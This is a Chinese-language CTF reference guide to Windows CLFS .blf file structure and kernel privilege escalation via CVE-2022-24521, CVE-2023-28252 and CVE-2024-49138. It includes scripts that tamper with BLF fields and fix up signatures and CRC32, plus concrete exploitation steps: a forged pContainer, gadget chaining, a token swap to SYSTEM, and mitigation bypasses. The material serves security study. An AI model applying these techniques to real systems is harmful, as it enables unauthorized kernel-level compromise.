---
title: CTF Pwn - Windows CLFS 日志文件格式与内核池溢出利用
categories: ["pwn"]
topics:
  - BLF 基础日志文件与六元数据块
  - CLFS 符号区与 cbSymbolZone 越界
  - 容器上下文 pContainer 指针伪造
  - CVE-2022-24521 / CVE-2023-28252 / CVE-2024-49138
  - SEH 与容器状态机
  - Win10 22H2 与 Win11 版本差异
signals:
  - clfs
  - blf
  - clfs.sys
  - createlogfile
  - addlogcontainer
  - cbsymbolzone
  - pcontainer
  - cve-2023-28252
load_when: 题目给出 .blf 文件、clfs.sys 驱动或"日志服务提权"描述，需要解析 BLF 元数据块、篡改相对偏移制造越界、走内核池溢出或 vtable 劫持拿 SYSTEM。
---

# CTF Pwn - Windows CLFS 日志文件格式与内核池溢出利用

> **适用版本**: Windows 10 22H2（clfs.sys 10.0.19045.x）、Win11 22H2/23H2（10.0.22621/22631）；元数据块 MajorVersion = 0x15
> **最后更新**: 2026-12-04
> **覆盖**: BLF 布局、块头与扇区签名、CLFSHASHSYM 符号区、pContainer 伪造、CVE-2022-24521 / 2023-28252 / 2024-49138、CRC32 重算、版本差异
> **参考**: Alex Ionescu clfs-docs、Securelist CLFS 系列、HN Security CVE-2024-49138 分析、MSRC

---

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

---

## 识别与 Triage

CLFS 题分两类：**离线 BLF 改文件**（给 .blf，改字段过校验）与**内核漏洞复现**（给 clfs.sys 或 patch diff，写触发链）。先分清，否则会在没有调试器时硬啃偏移。

第一信号：

- 文件头出现 ASCII `BLFHHH10`，或扩展名 `.blf` 旁边跟一个容器文件。
- 题干出现 `CreateLogFile`、`AddLogContainer`、`clfs.sys`、`CClfsBaseFilePersisted`。
- 0x800 处是 `15 00 03 00` 这种 `MajorVersion=0x15` 的小端结构，每个 0x200 扇区尾部有两字节签名（如 `10 03`）。
- 题干提到 Nokoyawa、勒索软件、在野利用、PreviousMode、Arbg。

五分钟检查清单（可直接复制）：

```bash
xxd -l 0x40 log.blf                      # BLFHHH10 与头部
file log.blf; ls -l log.blf*             # BLF 与容器
xxd -s 0x800 -l 0x80 log.blf             # General 块头（新生成 BLF 常在 0x800）
grep -abo 'container1' log.blf | head    # 符号名定位上下文
```

| 现象 | 推断 | 下一步 |
|---|---|---|
| 0x800 处 MajorVersion=0x15 | 标准 General 元数据块 | 按 RecordOffsets[0] 取 base record |
| 每 0x200 尾两字节都等于 `XX Usn` | 扇区签名完整未篡改 | 改字段后必须同步签名 |
| Usn 与签名第二字节不符 | 有人改过 Usn | 重算签名与 CRC32 |
| rgContainers 里出现 < 0x1338 的偏移 | 越界前置条件 | LoadContainerQ 会走 error 分支 |
| pContainer 非 0（磁盘上应为 0） | 伪造指针企图劫持 | 查其指向是否用户可控地址 |

## 核心知识点

### BLF 布局与六元数据块

BLF 由 6 个元数据块组成，只有 3 种类型加影子副本：

| # | 块 | eBlockType | 新生成 BLF 常见偏移 |
|---|---|---|---|
| 0 | Control | 0 | 0x0 |
| 1 | Control Shadow | 1 | 0x2000 |
| 2 | General | 2 | 0x800 |
| 3 | General Shadow | 3 | 0x4C00 |
| 4 | Scratch | 4 | 随日志大小 |
| 5 | Scratch Shadow | 5 | 随日志大小 |

- Control 块记录是 `CLFS_CONTROL_RECORD`，其 `rgBlocks[6]` 给出每块的 `cbImage`、文件内 `cbOffset`，以及**内核指针占位**——载入内存后这里被写成 `m_rgBlocks[i].pbImage`。
- General 块记录是 `CLFS_BASE_RECORD_HEADER`，约占 10 个扇区，装 clients / containers / security 三套符号表。
- 每扇区 0x200 字节，末 2 字节是扇区签名，被签名顶掉的原始字节存放在 `SignaturesOffset` 指向的签名数组里。
- 新生成 BLF 布局确定，利用代码通常先 `CreateLogFile` 生成模板再按硬编码偏移打补丁。

### CLFS_LOG_BLOCK_HEADER 与扇区签名解码

每块起始是 `CLFS_LOG_BLOCK_HEADER`（70 字节，非 8 字节对齐整齐数）：

```c
typedef struct _CLFS_LOG_BLOCK_HEADER {
    UCHAR  MajorVersion;        // +0x00 必须 0x15
    UCHAR  MinorVersion;        // +0x01 必须 0
    UCHAR  Usn;                 // +0x02 与扇区签名第二字节绑定
    CLFS_CLIENT_ID ClientId;    // +0x04
    USHORT TotalSectorCount;    // +0x0C
    USHORT ValidSectorCount;    // +0x0E
    ULONG  Padding;             // +0x10
    ULONG  Checksum;            // +0x14 CRC32，0 与 -1 视为免检
    ULONG  Flags;               // +0x18 bit0 = 已编码
    CLFS_LSN CurrentLsn;        // +0x1C
    CLFS_LSN NextLsn;           // +0x24
    ULONG  RecordOffsets[16];   // +0x2C，只用 [0]
    ULONG  SignaturesOffset;    // +0x6C 须 8 字节对齐
} CLFS_LOG_BLOCK_HEADER;
```

`ClfsDecodeBlockPrivate` 校验顺序：版本（`0xC01A0009`）→ `n_sectors >= TotalSectorCount`（`0xC01A000A`）→ `SignaturesOffset` 8 字节对齐且 `+ 2*n_sectors <= block_size` → 逐扇区比对签名第一字节的 `DATA 0x04 / OWNER 0x08 / BASE 0x10 / END 0x20 / BEGIN 0x40` 位与位置吻合、第二字节等于 `Usn`（`0xC01A0002`）→ 用签名数组还原原始字节 → CRC32（多项式 0x04C11DB7）。

### 符号区：CLFSHASHSYM / 客户端 / 容器上下文

`cbSymbolZone` 是符号区游标：新 symbol 从 `CLFS_BASE_RECORD_HEADER` 之后生长，内核用 `base + RecordOffsets[0] + cbSymbolZone` 得 `pbSymbolZone`。把它改大，新写入的上下文就落到块外，这是越界写第一步（池上布局需实测）。

- 每个 symbol = `CLFSHASHSYM`（0x30 字节）+ 紧跟的 `CLFS_*_CONTEXT`；部分函数直接取 context 地址减 12/减 16 读 `cbSymName`、`cbOffset`，二者必须紧邻。
- `rgClientSymTbl[11] / rgContainerSymTbl[11] / rgSecuritySymTbl` 存**相对 base record 的偏移**，索引由 `ClfsHashPJW(路径全名)` 得到，不是顺序下标。
- `rgClients[]` / `rgContainers[]` 存同一批 context 偏移，绕过哈希结构；两套寻址并存正是漏洞温床。

```c
typedef struct _CLFS_CONTAINER_CONTEXT {
    CLFS_NODE_ID cidNode;            // +0x00
    ULONGLONG    cbContainer;        // +0x08
    CLFS_CONTAINER_ID cidContainer;  // +0x10
    CLFS_CONTAINER_ID cidQueue;      // +0x14
    union { CClfsContainer *pContainer; ULONGLONG ullAlignment; }; // +0x18
    CLFS_USN     usnCurrent;         // +0x20
    CLFS_CONTAINER_STATE eState;     // +0x24
    ULONG        cbPrevOffset;       // +0x28
    ULONG        cbNextOffset;       // +0x2C
} CLFS_CONTAINER_CONTEXT;
```

`pContainer` 在磁盘上必须为 0，载入内存后被填成内核指针。**伪造它就能让内核把任意地址当 `CClfsContainer` 解引用并调虚表**——这是所有 CLFS 提权利用的收敛点。

### 三个关键 CVE 的根因与触发条件

- **CVE-2022-24521 / CVE-2023-23376**：分别在 2022-04、2023-02 修补，均在野利用。根因是 BLF 元数据校验不完整，篡改后的符号/上下文被当作可信数据使用。
- **CVE-2023-28252**：2023-04 修补，Nokoyawa 在野利用。目标是 `CLFS_CONTROL_RECORD`，篡改块索引绕过 `iExtendBlock` / `iFlushBlock` 的下标校验，得到可控越界写，再转成任意地址自增。
- **CVE-2024-49138**：2024-12-10 用 KB5048685 修补（Win11 22H2/23H2），在野。补丁修了**两处**：`CClfsBaseFilePersisted::LoadContainerQ()` 与 `WriteMetadataBlock()`，均为堆溢出（CWE-122），本质是"释放后再用被篡改的 `pContainer` 取虚表指针"。
- LoadContainerQ 触发要点：`SignaturesOffset` 挪成跨两扇区且与某扇区签名重叠；`ullDumpCount` 置偶数使写回时 `Usn` +1，令 `ClfsEncodeBlock` 产出的块再被 `ClfsDecodeBlock` 判非法，`ReleaseMetadataBlock` 于是释放 General 块；随后内核从被篡改区域取 `pContainer` 并 `call [rcx]`。公开 PoC 把 `pContainer` 设成 `0x2100000`，伪造假虚表先跳 `nt!PoFxProcessorNotification` 再转 `nt!DbgkpTriageDumpRestoreState`，得 8 字节任意写。

### Win10 22H2 与 Win11 的版本差异

- 元数据块协议未变（仍是 MajorVersion 0x15），变的是 `clfs.sys` 内部偏移与块在文件中的落点，**硬编码文件偏移必须按 build 校准**（0x800 / 0x4C00 会漂移，需实测）。
- Win11 24H2 起 `NtQuerySystemInformation` 需要 `SeDebugPrivilege`，且 `_KTHREAD.PreviousMode` 手法被缓解，公开 PoC 该路径失效，替代路线是 I/O Ring 等自建读写原语。
- 池布局差异：块对象与 `CLFS_CONTAINER_CONTEXT` 在不同 build 的分配尺寸与隔离策略不同，跨版本复用同一 spray 参数通常崩在 `bad pool header`。
- 静态偏移建议改为对 `ntoskrnl.exe` 做特征码/哈希搜索，或用 PDB 符号服务器按哈希取符号。

## 攻击链与解题流程

### Step 1 判定题型与解析块表

前提：题目给文件或能跑的用户态入口；0x800 处是 `15 00 xx`。失败分支：只有 clfs.sys 与 dump 则转静态逆向；0x800 不是 0x15 就扫全文件找 `15 00` 且第三字节小的位置。

```bash
python3 - <<'EOF'
import struct
d=open('chal.blf','rb').read(); print('magic',d[:8],'size',hex(len(d)))
for off in (0x800,0x4c00):
    tsc,=struct.unpack_from('<H',d,off+0x0c); ck,=struct.unpack_from('<I',d,off+0x14)
    ro,=struct.unpack_from('<I',d,off+0x2c); so,=struct.unpack_from('<I',d,off+0x6c)
    print(hex(off),hex(d[off]),d[off+1],d[off+2],'sec',tsc,'crc',hex(ck),'rec',hex(off+ro),'sig',hex(so))
EOF
```

### Step 2 定位可篡改字段

前提：base record 偏移已求出。失败分支：`rgContainers` 全 0 说明没有容器 symbol，需先 `AddLogContainer` 造一个。

```bash
python3 - <<'EOF'
import struct
d=open('chal.blf','rb').read(); base=0x800
rec=base+struct.unpack_from('<I',d,base+0x2c)[0]
for off in range(rec, rec+0x1200, 0x10):      # rgContainers 确切偏移需按 build 实测
    v,=struct.unpack_from('<I',d,off)
    if 0 < v < 0x2000: print(hex(off-base), hex(v))
EOF
```

### Step 3 改字段并重算签名与 CRC32

前提：明确要改的字段（`cbSymbolZone` / `rgContainers[]` / `SignaturesOffset` / `pContainer`）。失败分支：只改 CRC 不改扇区签名，`ClfsDecodeBlock` 仍返回 `0xC01A0002`。

```bash
python3 - <<'EOF'
import binascii, struct
d=bytearray(open('chal.blf','rb').read()); SEC=0x200; base=0x800
usn=d[base+2]; n=struct.unpack_from('<H',d,base+0x0c)[0]
for i in range(n): d[base+i*SEC+SEC-1]=usn          # 扇区签名第二字节 = Usn
size=n*SEC; struct.pack_into('<I',d,base+0x14,0)
crc=binascii.crc32(bytes(d[base:base+size]))&0xffffffff
struct.pack_into('<I',d,base+0x14,crc)
open('patch.blf','wb').write(d); print('crc',hex(crc))
EOF
```

### Step 4 加载验证与提权面确认

前提：能在目标机执行 `CreateLogFile`。失败分支：返回 `0xC01A000A`（块字段越界）或 `0xC01A000D`（符号查表失败），按错误码回退改字段。流程固定为：`CreateLogFile` 建模板 → `AddLogContainer` → 覆盖 `.blf` → 再次 `CreateLogFile` 触发解析。

### Step 5 转任意读写并落地

前提：控制流可劫持到稳定 gadget（`PoFxProcessorNotification` + `DbgkpTriageDumpRestoreState` 组合）。失败分支：释放与取指针之间池被重分配，RCX 变随机值崩溃——用堆喷射或固定 `pContainer` 地址占位。

```bash
# 收尾：PreviousMode -> 0，SWAP _EPROCESS.Token -> SYSTEM，恢复后 spawn
python3 -c "print('NtWriteVirtualMemory 换 Token；记得把 PreviousMode 改回 1')"
```

## 常见变体与绕过

- **影子块选择**：`ReadMetadataBlock` 按 `CLFS_METADATA_RECORD_HEADER.DumpCount` 取"更新且有效"的一份。只改 General 不改 GeneralShadow，内核会回落到影子块，要一起改。
- **Checksum 免检**：`Checksum == 0` 或 `== 0xFFFFFFFF` 时跳过 CRC，但仍要过扇区签名。
- **`Flags & 1` 语义**：解码要求 bit0 已置位，编码要求未置位，方向写反必挂 `0xC01A000A`。
- **越小越好**：`rgContainers[k] < 0x1338` 触发 error 分支，是让 `LoadContainerQ` 提前跳到释放路径的常用钉子。
- **CVE-2023-28252 路线**：走 `CLFS_CONTROL_RECORD` 的 `iExtendBlock` / `iFlushBlock` 下标，绕过校验后是越界写而非 UAF，落地多用任意自增。
- **CVE-2024-49138 第二分支**：`WriteMetadataBlock()` 是另一处独立缺陷，PoC 在仓库 `second` 分支，参数与 `LoadContainerQ` 不通用。
- **缓解绕过**：24H2 后 `PreviousMode` 被掐，改走 I/O Ring 或直接改 PTE；data-only 思路可换成改 `EPROCESS.Protection`。

## 工具与脚本模板

解析块表并打印符号区（解题脚手架）：

```python
#!/usr/bin/env python3
import struct, sys
d = open(sys.argv[1], 'rb').read()
rec = struct.unpack_from('<I', d, 0x800+0x2c)[0] + 0x800   # control/base record 起点
print('magic', d[:8], 'size', len(d), 'rec', hex(rec))
for i in range(6):                                          # rgBlocks[6] 偏移需实测
    pb, cb, co, et = struct.unpack_from('<QIIi', d, rec+0x30+i*0x18)
    print(f"  block[{i}] type={et} file_off={co:#x} cbImage={cb:#x}")
for off in range(rec, min(rec+0x1400, len(d)), 0x10):       # 扫符号表里的相对偏移
    v = struct.unpack_from('<I', d, off)[0]
    if 0 < v < 0x2000: print(f"  {off-rec:#06x} -> {v:#06x}")
```

重算整块 CRC32 与扇区签名（改完必跑）：

```bash
python3 - patch.blf 0x800 <<'EOF'
import sys, struct, binascii
p, base = sys.argv[1], int(sys.argv[2], 0)
d = bytearray(open(p,'rb').read()); sec = 0x200
usn = d[base+2]; n = struct.unpack_from('<H', d, base+0x0c)[0]
for i in range(n): d[base+i*sec+sec-1] = usn      # 第二字节 = Usn
size = n*sec; struct.pack_into('<I', d, base+0x14, 0)
crc = binascii.crc32(bytes(d[base:base+size])) & 0xffffffff
struct.pack_into('<I', d, base+0x14, crc)
open(p,'wb').write(d); print(f"fixed: usn={usn} sectors={n} crc={crc:#010x}")
EOF
```

定位符号上下文：`python3 -c "d=open('chal.blf','rb').read();i=d.find(b'container1');print(hex(i), d[i-0x40:i].hex())"`

## 易错点与验证

| 现象 | 原因 | 验证方法 |
|---|---|---|
| 返回 `0xC01A000A` | `TotalSectorCount`/`SignaturesOffset` 超块长或未 8 字节对齐 | 比较 `SignaturesOffset + 2*n_sectors` 与块大小 |
| 返回 `0xC01A0002` | 扇区签名第二字节不等于 `Usn` | 逐扇区 dump 末两字节与 header Usn 比对 |
| 返回 `0xC01A0009` | 版本号不对 | 确认改的是块头而非记录头 |
| 返回 `0xC01A000D` | 哈希查表失败，`cbSymName`/`cbOffset` 错位 | 查 context 前 0x10 字节的 `CLFSHASHSYM` 是否完整 |
| 改完不生效 | 内核回落到 Shadow 块 | 同时改 General 与 GeneralShadow 的 `DumpCount` |
| 蓝屏 `BAD_POOL_HEADER` | 越界写打穿相邻池块 | 缩小越界长度或换更可控的分配尺寸 |
| 劫持到 `call [rcx]` 后崩溃 | 释放与取指针间池被重分配 | 预先在 `pContainer` 地址布局假对象并堆喷 |

## 进阶方向

- 用 `dissect.clfs.blf` 或自写 parser 把符号区画成图，找两套寻址（`rgXxxSymTbl` vs `rgXxx`）不一致的缝隙。
- 研究 `ClfsEncodeBlockPrivate` 与 `ClfsDecodeBlockPrivate` 的不对称性（编码要求 `Flags & 1 == 0`、解码要求 `!= 0`），这是"编码后再解码失败"类利用的根。
- 对比两版 `clfs.sys` 做 BinDiff，定位新增校验反推可绕字段。
- 结合容器状态机：`eState = ClfsContainerInitializing` 时 `LoadContainerQ` 会走 `FlushImage` 再 `CClfsContainer::Release`，这是 2024-49138 修补点核心，值得单独建模。
- 新缓解下的落地：I/O Ring 全读写原语、data-only 直接改 PTE 而非 cred。

## 参考来源

- [Alex Ionescu - Unofficial CLFS Documentation](https://github.com/ionescu007/clfs-docs)（访问于 2026-12-04）
- [Kaspersky Securelist - Windows CLFS 与勒索软件使用的五个漏洞](https://securelist.com/windows-clfs-exploits-ransomware/111560/)（访问于 2026-12-04）
- [Securelist - Exploit #5 CVE-2023-28252](https://securelist.com/windows-clfs-exploits-ransomware-cve-2023-28252/111601/)（访问于 2026-12-04）
- [HN Security - CVE-2024-49138 Windows CLFS heap-based buffer overflow analysis Part 1](https://hnsecurity.it/blog/cve-2024-49138-windows-clfs-heap-based-buffer-overflow-analysis-part-1/)（访问于 2026-12-04）
- [Exodus Intelligence - Exploiting a UAF in Windows CLFS](https://blog.exodusintel.com/2022/03/10/exploiting-a-use-after-free-in-windows-common-logging-file-system-clfs/)（访问于 2026-12-04）
- [MSRC Update Guide - CVE-2023-28252](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2023-28252)（访问于 2026-12-04）
- [MSRC Update Guide - CVE-2024-49138](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2024-49138)（访问于 2026-12-04）
- [Microsoft Learn - CreateLogFile (clfsw32.h)](https://learn.microsoft.com/en-us/windows/win32/api/clfsw32/nf-clfsw32-createlogfile)（访问于 2026-12-04）
- [MrAle98/CVE-2024-49138-POC](https://github.com/MrAle98/CVE-2024-49138-POC)（访问于 2026-12-04）